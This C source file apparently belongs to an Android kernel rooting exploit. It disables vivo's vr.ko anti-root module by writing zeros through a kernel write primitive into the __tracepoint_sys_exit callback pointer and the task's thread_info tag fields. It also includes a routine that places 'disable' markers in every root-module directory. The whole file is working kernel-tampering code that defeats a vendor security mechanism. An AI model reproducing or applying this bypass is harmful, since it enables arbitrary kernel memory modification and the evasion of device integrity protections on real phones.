/*
 * vivo vr.ko anti-root bypass.
 *
 * Identical to timer-native's defeat_vr() / wacom-native's vr.c:
 * vr.ko tags every shell/app-origin task in thread_info and reaps it from a
 * __tracepoint_sys_exit callback.  Three zero stores neutralise it:
 *
 *   __tracepoint_sys_exit + TP_FUNCS  tracepoint.funcs -> NULL (global kill path)
 *   task + TI_FLAGS                   thread_info.flags (work bit + tag A)
 *   task + TI_CPU                     cpu slot; tag B lives at +0x2c
 *
 * thread_info is 48 bytes (BTF), so both task stores stay inside it and
 * leave __state at +0x30 untouched.
 */
#include "histogram.h"

int vr_disarm(unsigned long long task, unsigned long long slide)
{
    unsigned long long tp = SYM_TP_SYS_EXIT + slide;

    if (!is_kernel_ptr(task)) {
        wlog("[!] vr: bad task %#llx, disarm aborted\n", task);
        return -1;
    }
    if (!slide) {
        wlog("[!] vr: no slide; sys_exit kill path left intact\n");
        return -1;
    }
    if (!is_writable(tp + TP_FUNCS, slide)) {
        wlog("[!] vr: tp+funcs %#llx outside .data/.bss\n", tp + TP_FUNCS);
        return -1;
    }
    wlog("[+] vr: de-tag task=%#llx (tp -> flags -> tagB)\n", task);
    /* The tracepoint store disables vr's sys_exit kill path globally; do it
     * first so a miss on the task stores cannot leave the child exposed. */
    if (hist_write8(tp + TP_FUNCS, 0, "vr.tp", VERIFY_EXACT) != 0)
        return -1;
    if (hist_write8(task + TI_FLAGS, 0, "vr.flags", VERIFY_TAG_A) != 0)
        return -1;
    if (hist_write8(task + TI_CPU, 0, "vr.tagB", VERIFY_TAG_B) != 0)
        return -1;
    wlog("[+] vr: de-tag done (tags A+B cleared, sys_exit kill disabled)\n");
    return 0;
}

/* Safemode, exactly as timer-native / wacom-native implement it: the rooted
 * child creates a `disable` marker in every module directory before ksud. */
void safemode_disable(void)
{
    DIR *md = opendir("/data/adb/modules");
    int n = 0;

    if (!md) {
        wlog("[safemode] cannot open /data/adb/modules: errno=%d\n", errno);
        return;
    }
    wlog("[safemode] disabling modules under /data/adb/modules\n");
    for (;;) {
        struct dirent *e = readdir(md);
        char path[512];
        int fd;

        if (!e)
            break;
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, ".."))
            continue;
        snprintf(path, sizeof(path), "/data/adb/modules/%s/disable", e->d_name);
        fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (fd < 0)
            wlog("[safemode] cannot disable %s: errno=%d\n", e->d_name, errno);
        else {
            close(fd);
            n++;
        }
    }
    closedir(md);
    wlog("[safemode] disabled %d module(s)\n", n);
}
